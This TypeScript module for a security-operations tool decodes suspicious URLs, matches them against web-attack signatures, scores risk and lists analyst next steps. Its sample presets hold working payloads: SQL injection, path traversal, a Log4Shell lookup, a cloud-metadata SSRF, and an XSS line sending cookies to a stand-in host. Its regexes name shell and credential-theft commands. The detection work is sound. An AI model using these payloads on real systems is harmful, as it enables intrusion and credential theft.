import { Severity } from '../types/soc';

export interface UrlDecodingStep {
  label: string;
  value: string;
  changed: boolean;
}

export interface DecodedBase64Snippet {
  paramOrContext: string;
  encoded: string;
  decoded: string;
}

export interface ParsedQueryParam {
  key: string;
  rawValue: string;
  decodedValue: string;
  suspicious: boolean;
}

export interface UrlAttackFinding {
  id: string;
  category: string;
  title: string;
  severity: Severity;
  mitreId: string;
  mitreName: string;
  location: string;
  matchedText: string;
  explanation: string;
}

export interface UrlAnalysisResult {
  originalInput: string;
  finalDecoded: string;
  isFullUrl: boolean;
  scheme: string;
  host: string;
  port: string;
  rawPath: string;
  normalizedPath: string;
  extension: string;
  queryString: string;
  fragment: string;
  encodingDepth: number;
  decodingSteps: UrlDecodingStep[];
  base64Snippets: DecodedBase64Snippet[];
  queryParams: ParsedQueryParam[];
  evasionIndicators: string[];
  findings: UrlAttackFinding[];
  riskScore: number;
  severity: Severity | 'Informational';
  classification:
    | 'High-Confidence Attack Pattern'
    | 'Suspicious / Needs Review'
    | 'Reconnaissance / Enumeration'
    | 'Sensitive Data Exposure'
    | 'No Attack Signature Detected';
  extractedIocs: Array<{ value: string; type: 'IP' | 'Domain' | 'URL' }>;
  recommendedSteps: string[];
}

export interface UrlSamplePreset {
  label: string;
  url: string;
  method: string;
  statusCode: string;
}

export const SAMPLE_ATTACK_URLS: UrlSamplePreset[] = [
  {
    label: 'SQLi (Huawei WAF)',
    url: 'https://api.corp-portal.example/v1/orders?id=1%20UNION%20SELECT%20username%2Cpassword%20FROM%20users--',
    method: 'GET',
    statusCode: '403',
  },
  {
    label: 'Double-Encoded Traversal',
    url: 'https://portal.corp.example/assets/download?file=%252e%252e%252f%252e%252e%252fetc%252fpasswd%00.png',
    method: 'GET',
    statusCode: '200',
  },
  {
    label: 'Tomcat ..;/ Bypass + Admin',
    url: '/api/public/..;/..;/actuator/env',
    method: 'GET',
    statusCode: '200',
  },
  {
    label: 'Log4Shell / JNDI Probe',
    url: 'https://auth.corp.example/login?user=%24%7Bjndi%3Aldap%3A%2F%2F185.220.101.47%3A1389%2FExploit%7D',
    method: 'GET',
    statusCode: '400',
  },
  {
    label: 'SSRF Cloud Metadata',
    url: 'https://hooks.corp.example/preview?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2Fiam%2Fsecurity-credentials%2F',
    method: 'GET',
    statusCode: '500',
  },
  {
    label: 'XSS + Base64 Cmd',
    url: 'https://shop.corp.example/search?q=%3Cscript%3Efetch(%27https%3A%2F%2Fevil-drop.xyz%2Fc%3F%27%2Bdocument.cookie)%3C%2Fscript%3E&payload=Y2F0IC9ldGMvcGFzc3dk',
    method: 'GET',
    statusCode: '200',
  },
  {
    label: 'Recon (/.env)',
    url: 'https://corp-portal.example/.env.production',
    method: 'GET',
    statusCode: '404',
  },
];

function safeDecodeURIComponent(str: string): string {
  try {
    return decodeURIComponent(str.replace(/\+/g, ' '));
  } catch {
    // Decode valid %XX sequences one by one if the full string has malformed escapes
    return str
      .replace(/\+/g, ' ')
      .replace(/%([0-9a-fA-F]{2})/g, (_m, hex: string) =>
        String.fromCharCode(parseInt(hex, 16))
      );
  }
}

function decodeHtmlEntities(str: string): string {
  return str
    .replace(/&#x([0-9a-fA-F]+);/g, (_m, hex: string) => {
      const code = parseInt(hex, 16);
      return Number.isFinite(code) && code > 0 && code < 0x110000 ? String.fromCodePoint(code) : _m;
    })
    .replace(/&#([0-9]+);/g, (_m, dec: string) => {
      const code = parseInt(dec, 10);
      return Number.isFinite(code) && code > 0 && code < 0x110000 ? String.fromCodePoint(code) : _m;
    })
    .replace(/&lt;/gi, '<')
    .replace(/&gt;/gi, '>')
    .replace(/&quot;/gi, '"')
    .replace(/&apos;|&#39;/gi, "'")
    .replace(/&amp;/gi, '&');
}

function decodeUnicodeEscapes(str: string): string {
  return str
    .replace(/%u([0-9a-fA-F]{4})/gi, (_m, hex: string) => String.fromCharCode(parseInt(hex, 16)))
    .replace(/\\u([0-9a-fA-F]{4})/gi, (_m, hex: string) => String.fromCharCode(parseInt(hex, 16)));
}

function normalizePath(rawPath: string): string {
  if (!rawPath) return '/';
  let p = rawPath.replace(/\\/g, '/').replace(/;[^/]*/g, '');
  const segments = p.split('/');
  const resolved: string[] = [];
  for (const seg of segments) {
    if (!seg || seg === '.') continue;
    if (seg === '..') {
      resolved.pop();
    } else {
      resolved.push(seg);
    }
  }
  const joined = '/' + resolved.join('/');
  return joined;
}

function detectBase64Snippets(params: ParsedQueryParam[]): DecodedBase64Snippet[] {
  const out: DecodedBase64Snippet[] = [];
  const b64Regex = /^[A-Za-z0-9+/]{12,}={0,2}$/;

  for (const p of params) {
    const candidate = p.decodedValue.trim();
    if (!b64Regex.test(candidate) || candidate.length % 4 === 1) continue;
    // Pad if needed for standard atob
    const padded =
      candidate.length % 4 === 0
        ? candidate
        : candidate + '='.repeat(4 - (candidate.length % 4));
    try {
      const decoded = atob(padded);
      const printableRatio =
        decoded.length > 0
          ? [...decoded].filter((ch) => {
              const code = ch.charCodeAt(0);
              return code === 9 || code === 10 || code === 13 || (code >= 32 && code <= 126);
            }).length / decoded.length
          : 0;
      if (printableRatio >= 0.85 && decoded.trim().length >= 4) {
        out.push({
          paramOrContext: `Query param "${p.key}"`,
          encoded: candidate,
          decoded: decoded.slice(0, 260),
        });
      }
    } catch {
      // Not valid base64
    }
  }
  return out;
}

interface SignatureRule {
  id: string;
  category: string;
  title: string;
  severity: Severity;
  mitreId: string;
  mitreName: string;
  pattern: RegExp;
  explanation: string;
}

const SIGNATURE_RULES: SignatureRule[] = [
  {
    id: 'sqli-union',
    category: 'SQL Injection',
    title: 'UNION-Based SQL Injection',
    severity: 'Critical',
    mitreId: 'T1190',
    mitreName: 'Exploit Public-Facing Application',
    pattern: /\bunion\s+(all\s+)?select\b/i,
    explanation: 'Attempts to append a forged SELECT statement to extract database rows (such as credentials or PII).',
  },
  {
    id: 'sqli-logic',
    category: 'SQL Injection',
    title: 'SQL Boolean / Tautology or Comment Injection',
    severity: 'High',
    mitreId: 'T1190',
    mitreName: 'Exploit Public-Facing Application',
    pattern: /('\s*(or|and)\s+'?\w+'?\s*=\s*'?\w+'?|\bor\s+1\s*=\s*1\b|\bselect\b.{0,30}\bfrom\b|\binformation_schema\b|\bload_file\s*\(|;\s*drop\s+table\b|--\s*$|\/\*.*?\*\/)/i,
    explanation: 'Uses SQL logic manipulation, schema enumeration, or comment truncation to alter backend database queries.',
  },
  {
    id: 'sqli-time',
    category: 'SQL Injection',
    title: 'Blind Time-Based SQL Injection',
    severity: 'High',
    mitreId: 'T1190',
    mitreName: 'Exploit Public-Facing Application',
    pattern: /\b(sleep\s*\(|pg_sleep\s*\(|waitfor\s+delay|benchmark\s*\()/i,
    explanation: 'Triggers deliberate database delays to infer query truthiness when results are not returned directly.',
  },
  {
    id: 'jndi-log4shell',
    category: 'JNDI / Log4Shell',
    title: 'JNDI Lookup / Log4Shell Exploitation Attempt',
    severity: 'Critical',
    mitreId: 'T1190',
    mitreName: 'Exploit Public-Facing Application',
    pattern: /(\$\{\s*jndi\s*:|\b(ldap|ldaps|rmi|iiop|dns):\/\/)/i,
    explanation: 'Attempts remote class loading or outbound lookup via Java JNDI expression injection (CVE-2021-44228 class).',
  },
  {
    id: 'cmd-injection',
    category: 'Command Injection',
    title: 'OS Command Injection / Remote Execution Probe',
    severity: 'Critical',
    mitreId: 'T1059',
    mitreName: 'Command and Scripting Interpreter',
    pattern: /(;\s*(cat|id|whoami|uname|ls|pwd|curl|wget|nc|bash|sh|chmod|python|perl)\b|\|\s*(cat|id|whoami|uname|sh|bash|nc)\b|&&\s*(cat|id|whoami|curl|wget|powershell|cmd)\b|\$\([^)]+\)|`[^`]+`|\/bin\/(sh|bash)\b|\bcmd\.exe\b|\bpowershell(\.exe)?\b)/i,
    explanation: 'Injects shell metacharacters or interpreter commands attempting to execute arbitrary OS commands on the server.',
  },
  {
    id: 'path-traversal',
    category: 'Path Traversal / LFI',
    title: 'Directory Traversal / Local File Inclusion',
    severity: 'Critical',
    mitreId: 'T1005',
    mitreName: 'Data from Local System',
    pattern: /(\.\.[\/\\]|\.\.;\/|\/etc\/(passwd|shadow|hosts|issue)|\/proc\/self\/environ|\bwin\.ini\b|\bboot\.ini\b|php:\/\/(filter|input)|expect:\/\/|file:\/\/)/i,
    explanation: 'Tries to escape the intended web directory or invoke stream wrappers to read sensitive host files or source code.',
  },
  {
    id: 'ssrf-metadata',
    category: 'SSRF',
    title: 'Cloud Metadata / Internal SSRF Target',
    severity: 'Critical',
    mitreId: 'T1552.005',
    mitreName: 'Cloud Instance Metadata API',
    pattern: /(169\.254\.169\.254|metadata\.google\.internal|100\.100\.100\.200|gopher:\/\/|dict:\/\/)/i,
    explanation: 'Directs the server to query cloud instance metadata endpoints (often used to steal temporary IAM credentials).',
  },
  {
    id: 'ssrf-loopback',
    category: 'SSRF',
    title: 'Loopback / Internal IP Embedded in Parameter',
    severity: 'High',
    mitreId: 'T1190',
    mitreName: 'Exploit Public-Facing Application',
    pattern: /https?:\/\/(localhost|127\.0\.0\.1|0\.0\.0\.0|\[::1\]|10\.\d{1,3}\.\d{1,3}\.\d{1,3}|192\.168\.\d{1,3}\.\d{1,3}|172\.(1[6-9]|2\d|3[0-1])\.\d{1,3}\.\d{1,3})/i,
    explanation: 'Supplies an internal or loopback URL inside a parameter, potentially pivoting through the server into private services.',
  },
  {
    id: 'xss-script',
    category: 'Cross-Site Scripting (XSS)',
    title: 'Reflected XSS / Script Injection',
    severity: 'High',
    mitreId: 'T1059.007',
    mitreName: 'JavaScript',
    pattern: /(<\s*script\b|javascript\s*:|data\s*:\s*text\/html|\bon(error|load|click|mouseover|focus|submit)\s*=|\bdocument\.(cookie|domain|write)|<\s*(svg|iframe|img)\b[^>]{0,80}=|\balert\s*\()/i,
    explanation: 'Injects executable HTML/JavaScript markup aiming to hijack sessions, steal cookies, or act as a victim user.',
  },
  {
    id: 'ssti',
    category: 'Template Injection (SSTI)',
    title: 'Server-Side Template Injection Expression',
    severity: 'High',
    mitreId: 'T1190',
    mitreName: 'Exploit Public-Facing Application',
    pattern: /(\{\{\s*[\w\d\s*+\-/'".]+\s*\}\}|\$\{\s*\d+\s*[*+\-]\s*\d+\s*\}|<%=|\#\{[^}]+\})/,
    explanation: 'Contains template syntax commonly used to test or exploit server-side template engines for code execution.',
  },
  {
    id: 'nosqli',
    category: 'NoSQL Injection',
    title: 'NoSQL Operator Injection',
    severity: 'High',
    mitreId: 'T1190',
    mitreName: 'Exploit Public-Facing Application',
    pattern: /(\[\s*\$(ne|gt|gte|lt|lte|in|nin|regex|where|exists)\s*\]|"\$(ne|gt|gte|lt|lte|regex|where)"\s*:)/i,
    explanation: 'Supplies MongoDB/NoSQL query operators to bypass authentication checks or dump collections.',
  },
  {
    id: 'xxe',
    category: 'XXE',
    title: 'XML External Entity Declaration',
    severity: 'High',
    mitreId: 'T1190',
    mitreName: 'Exploit Public-Facing Application',
    pattern: /(<!\s*(doctype|entity)\b|system\s+["']file:\/\/)/i,
    explanation: 'Contains XML DTD/ENTITY declarations typical of XXE attacks targeting local files or internal endpoints.',
  },
  {
    id: 'webshell',
    category: 'Webshell Probe',
    title: 'Known Webshell / Backdoor File Path',
    severity: 'High',
    mitreId: 'T1505.003',
    mitreName: 'Server Software Component: Web Shell',
    pattern: /\b(webshell|c99|r57|wso|alfa|b374k|china.?chopper|shell|cmd)\.(php|jsp|jspx|asp|aspx)\b/i,
    explanation: 'Requests a filename strongly associated with web backdoors or attacker-dropped command consoles.',
  },
  {
    id: 'recon-sensitive',
    category: 'Reconnaissance / Sensitive File',
    title: 'Sensitive Configuration, Secret, or Admin Path Probe',
    severity: 'Medium',
    mitreId: 'T1595.002',
    mitreName: 'Active Scanning: Vulnerability Scanning',
    pattern: /(\/\.env(\.\w+)?|\/\.git(\/|$)|\/wp-(admin|login\.php)|\/xmlrpc\.php|\/phpmyadmin|\/actuator(\/|\b)|\/swagger|\/server-status|\/web\.config|\/backup\.(sql|zip|tar)|\/id_rsa|\/\.aws\/credentials|\/adminer)/i,
    explanation: 'Probes exposed config files, version control metadata, framework actuator endpoints, or admin consoles.',
  },
  {
    id: 'open-redirect',
    category: 'Open Redirect',
    title: 'External URL Redirect Parameter',
    severity: 'Medium',
    mitreId: 'T1566',
    mitreName: 'Phishing',
    pattern: /\b(redirect|redirect_uri|next|return|return_url|url|dest|continue|goto)=((https?:)?\/\/[^&\s]+)/i,
    explanation: 'Redirects users to an arbitrary external URL; verify whether the destination domain is explicitly allow-listed.',
  },
  {
    id: 'secret-in-url',
    category: 'Sensitive Data Exposure',
    title: 'Credential or Secret Token Passed in URL Query',
    severity: 'Medium',
    mitreId: 'T1552.001',
    mitreName: 'Unsecured Credentials: Credentials In Files',
    pattern: /\b(password|passwd|pwd|api_?key|access_?token|auth_?token|secret|client_secret|aws_access_key_id|jwt)=([^&\s]{4,})/i,
    explanation: 'Sensitive credentials or tokens in URLs are routinely logged in plain text across WAFs, proxies, browsers, and SIEMs.',
  },
];

const SEVERITY_WEIGHT: Record<Severity, number> = {
  Critical: 35,
  High: 24,
  Medium: 12,
  Low: 6,
};

const SEV_ORDER: Record<Severity | 'Informational', number> = {
  Critical: 4,
  High: 3,
  Medium: 2,
  Low: 1,
  Informational: 0,
};

export function analyzeUrlPath(
  rawInput: string,
  method = 'GET',
  statusCode = 'Unknown'
): UrlAnalysisResult {
  const originalInput = rawInput.trim();
  const decodingSteps: UrlDecodingStep[] = [
    { label: 'Original Input', value: originalInput, changed: false },
  ];

  // Iterative URL decoding (up to 4 passes to catch double/triple encoding)
  let current = originalInput;
  let encodingDepth = 0;
  for (let pass = 1; pass <= 4; pass++) {
    const next = safeDecodeURIComponent(current);
    if (next !== current) {
      encodingDepth += 1;
      decodingSteps.push({
        label: `URL-Decode Pass ${pass}`,
        value: next,
        changed: true,
      });
      current = next;
    } else {
      break;
    }
  }

  const afterUnicode = decodeUnicodeEscapes(current);
  if (afterUnicode !== current) {
    decodingSteps.push({
      label: 'Unicode / %u Unescape',
      value: afterUnicode,
      changed: true,
    });
    current = afterUnicode;
  }

  const afterHtml = decodeHtmlEntities(current);
  if (afterHtml !== current) {
    decodingSteps.push({
      label: 'HTML Entity Decode',
      value: afterHtml,
      changed: true,
    });
    current = afterHtml;
  }

  const finalDecoded = current;

  // Component Parsing (never contacts the network)
  let isFullUrl = false;
  let scheme = 'N/A';
  let host = 'N/A';
  let port = 'N/A';
  let rawPath = '/';
  let queryString = '';
  let fragment = '';

  if (/^https?:\/\//i.test(originalInput)) {
    isFullUrl = true;
    try {
      const parsed = new URL(originalInput);
      scheme = parsed.protocol.replace(':', '');
      host = parsed.hostname;
      port = parsed.port || (scheme === 'https' ? '443' : '80');
      rawPath = parsed.pathname || '/';
      queryString = parsed.search ? parsed.search.slice(1) : '';
      fragment = parsed.hash ? parsed.hash.slice(1) : '';
    } catch {
      rawPath = originalInput;
    }
  } else {
    const hashIdx = originalInput.indexOf('#');
    const withoutHash = hashIdx >= 0 ? originalInput.slice(0, hashIdx) : originalInput;
    if (hashIdx >= 0) fragment = originalInput.slice(hashIdx + 1);
    const qIdx = withoutHash.indexOf('?');
    if (qIdx >= 0) {
      rawPath = withoutHash.slice(0, qIdx) || '/';
      queryString = withoutHash.slice(qIdx + 1);
    } else {
      rawPath = withoutHash || '/';
    }
  }

  const decodedPath = decodeHtmlEntities(decodeUnicodeEscapes(safeDecodeURIComponent(safeDecodeURIComponent(rawPath))));
  const normalizedPath = normalizePath(decodedPath);
  const extMatch = normalizedPath.match(/\.([a-zA-Z0-9]{1,10})$/);
  const extension = extMatch ? `.${extMatch[1].toLowerCase()}` : 'None';

  // Parse query params
  const queryParams: ParsedQueryParam[] = [];
  if (queryString) {
    for (const pair of queryString.split('&')) {
      if (!pair) continue;
      const eqIdx = pair.indexOf('=');
      const rawKey = eqIdx >= 0 ? pair.slice(0, eqIdx) : pair;
      const rawVal = eqIdx >= 0 ? pair.slice(eqIdx + 1) : '';
      const key = safeDecodeURIComponent(rawKey);
      let decVal = rawVal;
      for (let i = 0; i < 3; i++) {
        const next = safeDecodeURIComponent(decVal);
        if (next === decVal) break;
        decVal = next;
      }
      decVal = decodeHtmlEntities(decodeUnicodeEscapes(decVal));
      queryParams.push({
        key,
        rawValue: rawVal,
        decodedValue: decVal,
        suspicious: false,
      });
    }
  }

  const base64Snippets = detectBase64Snippets(queryParams);

  // Evasion Indicators
  const evasionIndicators: string[] = [];
  if (encodingDepth >= 2) {
    evasionIndicators.push(
      `Multi-pass URL encoding detected (${encodingDepth} decoding passes) — common WAF evasion tactic.`
    );
  }
  if (/%00|\x00|\\0/i.test(originalInput) || finalDecoded.includes('\0')) {
    evasionIndicators.push('Null byte (%00) detected — often used to truncate file extension checks.');
  }
  if (/\.\.;\/|;[^/]*\//.test(decodedPath) || /\.\.;\//.test(rawPath)) {
    evasionIndicators.push('Semicolon path parameter traversal (..;/) — known reverse-proxy/Tomcat/Spring normalization bypass.');
  }
  if (rawPath.includes('\\') || decodedPath.includes('\\')) {
    evasionIndicators.push('Backslash path separator detected inside URL path.');
  }
  if (rawPath.includes('//')) {
    evasionIndicators.push('Repeated slashes (//) detected — may bypass strict prefix ACL rules.');
  }
  if (afterUnicode !== current && decodingSteps.some((s) => s.label === 'Unicode / %u Unescape')) {
    evasionIndicators.push('Unicode / %u escape encoding detected.');
  }
  if (base64Snippets.length > 0) {
    evasionIndicators.push(
      `Detected ${base64Snippets.length} Base64-encoded query value(s) containing readable text.`
    );
  }
  if (originalInput.length > 500) {
    evasionIndicators.push(`Abnormally long URL (${originalInput.length} characters) — check for buffer overflow or padding evasion.`);
  }

  // Run signature checks across Path, each Query Param, Fragment, Base64 decoded payloads, and Full Decoded string
  const findings: UrlAttackFinding[] = [];
  const seenFindingKey = new Set<string>();

  const scanTarget = (text: string, location: string) => {
    if (!text) return;
    for (const rule of SIGNATURE_RULES) {
      const m = text.match(rule.pattern);
      if (m) {
        const key = `${rule.id}:${location}`;
        if (seenFindingKey.has(key)) continue;
        // Avoid duplicating identical rule match on full URL if already matched specifically on path or param
        if (
          location === 'Decoded URL' &&
          [...seenFindingKey].some((k) => k.startsWith(`${rule.id}:`))
        ) {
          continue;
        }
        seenFindingKey.add(key);
        findings.push({
          id: `${rule.id}-${findings.length + 1}`,
          category: rule.category,
          title: rule.title,
          severity: rule.severity,
          mitreId: rule.mitreId,
          mitreName: rule.mitreName,
          location,
          matchedText: m[0].slice(0, 120),
          explanation: rule.explanation,
        });
      }
    }
  };

  scanTarget(decodedPath, 'Path');
  for (const qp of queryParams) {
    const before = findings.length;
    scanTarget(`${qp.key}=${qp.decodedValue}`, `Param: ${qp.key}`);
    scanTarget(qp.decodedValue, `Param: ${qp.key}`);
    if (findings.length > before) {
      qp.suspicious = true;
    }
  }
  if (fragment) {
    scanTarget(decodeHtmlEntities(safeDecodeURIComponent(fragment)), 'Fragment');
  }
  for (const b64 of base64Snippets) {
    scanTarget(b64.decoded, `Base64 (${b64.paramOrContext})`);
  }
  scanTarget(finalDecoded, 'Decoded URL');

  // Sort findings by severity
  findings.sort((a, b) => SEV_ORDER[b.severity] - SEV_ORDER[a.severity]);

  // Extract IOCs (host, embedded IPs, embedded external URLs/domains)
  const extractedIocs: Array<{ value: string; type: 'IP' | 'Domain' | 'URL' }> = [];
  const seenIoc = new Set<string>();
  const addIoc = (value: string, type: 'IP' | 'Domain' | 'URL') => {
    const clean = value.trim().replace(/[.,;:'")\]}>]+$/g, '');
    if (!clean || clean === 'N/A') return;
    const key = clean.toLowerCase();
    if (seenIoc.has(key)) return;
    seenIoc.add(key);
    extractedIocs.push({ value: clean, type });
  };

  if (isFullUrl && host !== 'N/A') {
    const isIp = /^(?:\d{1,3}\.){3}\d{1,3}$/.test(host);
    addIoc(host, isIp ? 'IP' : 'Domain');
  }
  // Embedded URLs in decoded text (skip if identical to the full input URL)
  const embeddedUrls = finalDecoded.match(/https?:\/\/[^\s"'<>]+/gi) || [];
  for (const u of embeddedUrls) {
    if (u.toLowerCase() !== originalInput.toLowerCase() && u.toLowerCase() !== finalDecoded.toLowerCase()) {
      addIoc(u, 'URL');
      try {
        const parsed = new URL(u);
        const isIp = /^(?:\d{1,3}\.){3}\d{1,3}$/.test(parsed.hostname);
        addIoc(parsed.hostname, isIp ? 'IP' : 'Domain');
      } catch {
        // ignore invalid URL
      }
    }
  }
  const ipMatches =
    finalDecoded.match(/\b(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)\b/g) || [];
  for (const ip of ipMatches) {
    addIoc(ip, 'IP');
  }

  // Risk Score (0-100)
  let rawScore = 0;
  const uniqueCategories = new Set<string>();
  for (const f of findings) {
    if (!uniqueCategories.has(f.category)) {
      rawScore += SEVERITY_WEIGHT[f.severity];
      uniqueCategories.add(f.category);
    } else {
      rawScore += Math.round(SEVERITY_WEIGHT[f.severity] * 0.35);
    }
  }
  rawScore += evasionIndicators.length * 8;
  // HTTP status modifier: successful responses to attack payloads warrant higher urgency
  if (findings.length > 0 && (statusCode === '200' || statusCode === '201' || statusCode === '302')) {
    rawScore += 12;
  }
  if (findings.length > 0 && statusCode === '500') {
    rawScore += 8;
  }
  const riskScore = Math.min(100, rawScore);

  let severity: Severity | 'Informational' = 'Informational';
  if (riskScore >= 70) severity = 'Critical';
  else if (riskScore >= 45) severity = 'High';
  else if (riskScore >= 20) severity = 'Medium';
  else if (riskScore > 0) severity = 'Low';

  let classification: UrlAnalysisResult['classification'] = 'No Attack Signature Detected';
  if (findings.some((f) => f.severity === 'Critical') || riskScore >= 65) {
    classification = 'High-Confidence Attack Pattern';
  } else if (findings.some((f) => f.category === 'Sensitive Data Exposure') && findings.length === 1) {
    classification = 'Sensitive Data Exposure';
  } else if (findings.some((f) => f.category === 'Reconnaissance / Sensitive File') && findings.every((f) => f.severity !== 'Critical' && f.severity !== 'High')) {
    classification = 'Reconnaissance / Enumeration';
  } else if (findings.length > 0 || evasionIndicators.length > 0) {
    classification = 'Suspicious / Needs Review';
  }

  // Recommended SOC L1 next steps
  const recommendedSteps: string[] = [];
  if (findings.length === 0 && evasionIndicators.length === 0) {
    recommendedSteps.push('No known attack signatures matched. Confirm request volume, source IP reputation, and user-agent anomalies in SIEM logs.');
    recommendedSteps.push('If this URL was flagged by a WAF rule, review rule ID details for possible false-positive tuning.');
  } else {
    if (statusCode === '200' || statusCode === '201' || statusCode === '302') {
      recommendedSteps.push(`HTTP ${statusCode} response recorded — immediately inspect backend application logs and response body size to determine if the ${method} request succeeded.`);
    } else if (statusCode === '403' || statusCode === '406') {
      recommendedSteps.push(`Request appears blocked (HTTP ${statusCode}). Search WAF and origin logs for surrounding requests from the same source IP to verify no variant bypassed the rule.`);
    } else if (statusCode === '500') {
      recommendedSteps.push('HTTP 500 error indicates the payload may have triggered an unhandled server exception. Check application stack traces.');
    }
    if (evasionIndicators.length > 0) {
      recommendedSteps.push('Validate that WAF and reverse-proxy normalization match the backend framework (especially decoding passes and ..;/ handling).');
    }
    if (extractedIocs.length > 0) {
      recommendedSteps.push(`Enrich observed indicators (${extractedIocs.slice(0, 3).map((i) => i.value).join(', ')}) in Threat Intelligence.`);
    }
    if (findings.some((f) => f.severity === 'Critical')) {
      recommendedSteps.push('Escalate to SOC L2 with source IP, target host, HTTP status, and correlated SIEM logs if exploitation cannot be ruled out.');
    }
    if (findings.some((f) => f.category === 'Sensitive Data Exposure')) {
      recommendedSteps.push('Advise the application owner to move secrets out of URL query strings and rotate any exposed tokens/keys.');
    }
  }

  return {
    originalInput,
    finalDecoded,
    isFullUrl,
    scheme,
    host,
    port,
    rawPath,
    normalizedPath,
    extension,
    queryString,
    fragment,
    encodingDepth,
    decodingSteps,
    base64Snippets,
    queryParams,
    evasionIndicators,
    findings,
    riskScore,
    severity,
    classification,
    extractedIocs,
    recommendedSteps,
  };
}

/**
 * Extracts a URL or URI path candidate from freeform alert/event fields.
 */
export function extractUrlFromText(text: string): string | null {
  if (!text) return null;
  const fullUrl = text.match(/https?:\/\/[^\s"'<>|]+/i);
  if (fullUrl) return fullUrl[0];
  const reqPath = text.match(/\b(?:GET|POST|PUT|DELETE|PATCH|HEAD)\s+(\/[^\s"'<>|]*)/i);
  if (reqPath) return reqPath[1];
  const kvPath = text.match(/\b(?:request|requestUrl|uri|url|path)=["']?(\/[^\s"'<>|]+)["']?/i);
  if (kvPath) return kvPath[1];
  return null;
}
